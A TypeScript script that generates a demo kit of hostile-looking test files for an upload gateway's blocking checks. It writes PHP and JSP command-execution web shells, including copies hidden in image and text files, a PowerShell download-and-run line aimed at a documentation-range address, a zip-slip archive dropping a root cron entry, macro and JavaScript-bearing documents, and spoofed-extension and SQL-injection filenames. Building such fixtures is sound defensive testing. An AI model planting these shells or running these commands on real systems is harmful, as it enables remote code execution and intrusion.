/**
 * Builds the demo attack kit: safe test files, grouped by the threat classes of the project's
 * literature survey, for showing in the Upload Center what the gateway blocks, sends to review
 * and promotes. Every file is generated locally from the repository's own test fixtures;
 * nothing is downloaded and no file contains working malware:
 *   - "malware" samples use the industry-standard EICAR test string,
 *   - web shells / scripts are inert text (they only run if a server executes them),
 *   - executables are 64-byte PE/ELF headers with no code,
 *   - zip bombs are a few KB of zeros that *claim* to expand to gigabytes.
 *
 *   node --experimental-strip-types scripts/generate-attack-samples.ts [outputDir]
 *   (default: <system temp>/sug-demo-attack-kit, i.e. outside the repository)
 *
 * Windows Defender (or any antivirus on the demo laptop) may remove the EICAR files and some
 * web-shell samples as soon as they are written. That is the desktop antivirus doing its job;
 * re-run this script or exclude the output folder in Defender if you need those files.
 *
 * Expected results (verified end-to-end through the real pipeline) are in README.md, which is
 * written next to the files.
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {
  buildZip,
  buildHighRatioZipBombFixture,
  buildStreamingZipBombFixture,
  buildOverlappingZipFixture,
  buildCleanDocxFixture,
} from '../tests/fixtures/archive-builder.ts';
import * as F from '../tests/fixtures/format-fixtures.ts';

const out = path.resolve(process.argv[2] ?? path.join(os.tmpdir(), 'sug-demo-attack-kit'));
let count = 0;
const w = (dir: string, name: string, body: Buffer | string) => {
  fs.mkdirSync(path.join(out, dir), { recursive: true });
  fs.writeFileSync(path.join(out, dir, name), body);
  count++;
};

const EICAR = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
const PHP_SHELL = "<?php if (isset($_GET['cmd'])) { system($_GET['cmd']); } ?>";
const JSP_SHELL =
  '<%@ page import="java.io.*" %><% Runtime.getRuntime().exec(request.getParameter("cmd")); %>';
const PE = F.createEmbeddedPeBuffer(0); // "MZ" + PE header only, no code
const ELF = F.createEmbeddedElfBuffer(0);
const JPEG = F.createCleanJpegBuffer();
const PNG = F.createCleanPngBuffer();

// Minimal but valid Word package parts.
const CT_DOCX =
  '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>';
const RELS_DOCX =
  '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>';
const DOC_XML = (text: string) =>
  `<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>${text}</w:t></w:r></w:p></w:body></w:document>`;
const VBA_PROJECT = Buffer.concat([Buffer.from('d0cf11e0a1b11ae1', 'hex'), Buffer.alloc(512, 1)]);

/** Inserts a JPEG COM (comment) segment right after SOI — still a valid JPEG. */
function jpegWithComment(jpeg: Buffer, comment: string): Buffer {
  const body = Buffer.from(comment);
  const seg = Buffer.alloc(4);
  seg.writeUInt16BE(0xfffe, 0);
  seg.writeUInt16BE(body.length + 2, 2);
  return Buffer.concat([jpeg.subarray(0, 2), seg, body, jpeg.subarray(2)]);
}

// ── 00 safe files (control group: must be PROMOTED) ─────────────────────────────────────────
const D0 = '00-safe-files';
w(D0, 'clean-report.pdf', F.createCleanPdfBuffer());
w(D0, 'clean-contract.docx', buildCleanDocxFixture());
w(D0, 'clean-budget.csv', 'month,amount\nJan,1200\nFeb,1350\nMar,1410\n');
w(D0, 'clean-meeting-notes.txt', 'Meeting notes: ship the dashboard on Friday.\n');
w(D0, 'clean-photo.png', PNG);
w(D0, 'clean-photo.jpg', JPEG);
w(D0, 'clean-animation.gif', F.createCleanGifBuffer());

// ── 01 known malware signatures (ClamAV) ────────────────────────────────────────────────────
const D1 = '01-malware-signature';
w(D1, 'eicar-test-virus.txt', EICAR);
w(
  D1,
  'eicar-hidden-in-archive.zip',
  buildZip([
    { name: 'readme.txt', content: 'quarterly figures attached' },
    { name: 'payload/eicar.com', content: EICAR },
  ]),
);
w(
  D1,
  'eicar-hidden-in-word.docx',
  buildZip([
    { name: '[Content_Types].xml', content: CT_DOCX },
    { name: '_rels/.rels', content: RELS_DOCX },
    { name: 'word/document.xml', content: DOC_XML('Invoice') },
    { name: 'word/media/image1.bin', content: EICAR },
  ]),
);

// ── 02 web shells: unrestricted executable upload -> remote code execution ─────────────────
const D2 = '02-web-shell-upload';
w(D2, 'shell.php', PHP_SHELL);
w(D2, 'cmd.jsp', JSP_SHELL);
w(D2, 'webshell-hidden-in-notes.txt', `Team notes for Monday\n${PHP_SHELL}\n`);
w(D2, 'webshell-avatar.gif', Buffer.concat([Buffer.from('GIF89a'), Buffer.from(PHP_SHELL)]));
w(D2, 'webshell-in-photo-comment.jpg', jpegWithComment(JPEG, PHP_SHELL));

// ── 03 type spoofing / disguised executables ────────────────────────────────────────────────
const D3 = '03-type-spoofing';
w(D3, 'setup.exe', PE);
w(D3, 'invoice.pdf.exe', PE);
w(D3, 'fake-report-really-exe.pdf', PE);
w(D3, 'readme-really-linux-program.txt', ELF);
w(D3, 'photo-with-exe-appended.png', Buffer.concat([PNG, F.createEmbeddedPeBuffer(64)]));
w(D3, 'photo-really-png.jpg', PNG);

// ── 04 malicious documents (active content) ─────────────────────────────────────────────────
const D4 = '04-malicious-documents';
w(D4, 'pdf-with-javascript.pdf', F.createActiveContentPdfBuffer('javascript'));
w(D4, 'pdf-launch-action.pdf', F.createActiveContentPdfBuffer('launch'));
w(D4, 'pdf-obfuscated-javascript.pdf', F.createActiveContentPdfBuffer('hex_js'));
w(D4, 'pdf-compressed-javascript.pdf', F.createActiveContentPdfBuffer('flate_js'));
w(
  D4,
  'pdf-with-embedded-file.pdf',
  '%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles 4 0 R >> >>\nendobj\n' +
    '2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n' +
    '3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n' +
    '4 0 obj\n<< /Names [(payload.exe) 5 0 R] >>\nendobj\n' +
    '5 0 obj\n<< /Type /Filespec /F (payload.exe) >>\nendobj\n' +
    'trailer\n<< /Size 6 /Root 1 0 R >>\n%%EOF\n',
);
w(
  D4,
  'word-with-macro.docx',
  buildZip([
    {
      name: '[Content_Types].xml',
      content:
        '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>',
    },
    { name: 'word/document.xml', content: DOC_XML('Enable content to view') },
    { name: 'word/vbaProject.bin', content: VBA_PROJECT },
  ]),
);
w(
  D4,
  'excel-with-macro.xlsx',
  buildZip([
    {
      name: '[Content_Types].xml',
      content:
        '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>',
    },
    {
      name: 'xl/workbook.xml',
      content: '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>',
    },
    { name: 'xl/vbaProject.bin', content: VBA_PROJECT },
  ]),
);
w(
  D4,
  'word-remote-template.docx',
  buildZip([
    { name: '[Content_Types].xml', content: CT_DOCX },
    { name: '_rels/.rels', content: RELS_DOCX },
    { name: 'word/document.xml', content: DOC_XML('Quarterly report') },
    {
      name: 'word/settings.xml',
      content:
        '<?xml version="1.0"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><w:attachedTemplate r:id="rId1"/></w:settings>',
    },
    {
      name: 'word/_rels/settings.xml.rels',
      content:
        // 203.0.113.0/24 is a documentation-only address range (RFC 5737); nothing is fetched.
        '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://203.0.113.10/template.dotm" TargetMode="External"/></Relationships>',
    },
  ]),
);
w(
  D4,
  'powershell-download-and-run.txt',
  "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.10/update.ps1')\n",
);

// ── 05 archive attacks ──────────────────────────────────────────────────────────────────────
const D5 = '05-archive-attacks';
w(D5, 'zip-bomb-compression-ratio.zip', buildHighRatioZipBombFixture());
w(D5, 'zip-bomb-streaming.zip', buildStreamingZipBombFixture());
w(D5, 'zip-bomb-overlapping-entries.zip', buildOverlappingZipFixture());
w(
  D5,
  'zip-slip-path-traversal.zip',
  buildZip([
    { name: 'ok.txt', content: 'fine' },
    { name: '../../../etc/cron.d/evil', content: '* * * * * root sh' },
  ]),
);
let nested = buildZip([{ name: 'deep.txt', content: 'bottom' }]);
for (let i = 0; i < 5; i++) nested = buildZip([{ name: `level${i}.zip`, content: nested }]);
w(D5, 'zip-nested-too-deep.zip', nested);
w(
  D5,
  'zip-password-protected.zip',
  buildZip([{ name: 'secret.txt', content: 'hidden', isEncrypted: true }]),
);
w(
  D5,
  'zip-with-symlink.zip',
  buildZip([{ name: 'link', content: '/etc/passwd', isSymlink: true }]),
);
w(
  D5,
  'zip-with-hidden-exe.zip',
  buildZip([
    { name: 'readme.txt', content: 'run setup.exe to install' },
    { name: 'setup.exe', content: PE },
  ]),
);

// ── 06 polyglots and hidden trailing data ───────────────────────────────────────────────────
const D6 = '06-polyglot-files';
w(D6, 'pdf-zip-polyglot.pdf', F.createPdfZipPolyglotBuffer());
w(D6, 'gif-zip-polyglot.gif', F.createGifZipPolyglotBuffer());
w(D6, 'jpeg-zip-polyglot.jpg', F.createJpegZipPolyglotBuffer());
w(D6, 'jpeg-hidden-trailing-data.jpg', F.createTrailingJpegBuffer());
w(D6, 'png-hidden-trailing-data.png', F.createTrailingPngBuffer());

// ── 07 filename attacks ─────────────────────────────────────────────────────────────────────
const D7 = '07-filename-attacks';
// U+202E (right-to-left override) makes Explorer show "Payslip_exe.pdf"; the real type is .exe.
w(D7, 'Payslip_‮fdp.exe', PE);
w(D7, "'; DROP TABLE files;--.txt", 'Harmless content with a hostile file name.\n');

// ── 08 size and resource limits ─────────────────────────────────────────────────────────────
const D8 = '08-size-limits';
w(D8, 'empty-file.txt', '');
w(D8, 'oversize-51mb.csv', Buffer.alloc(51 * 1024 * 1024, 0x41));

console.log(`Wrote ${count} files to ${out}`);
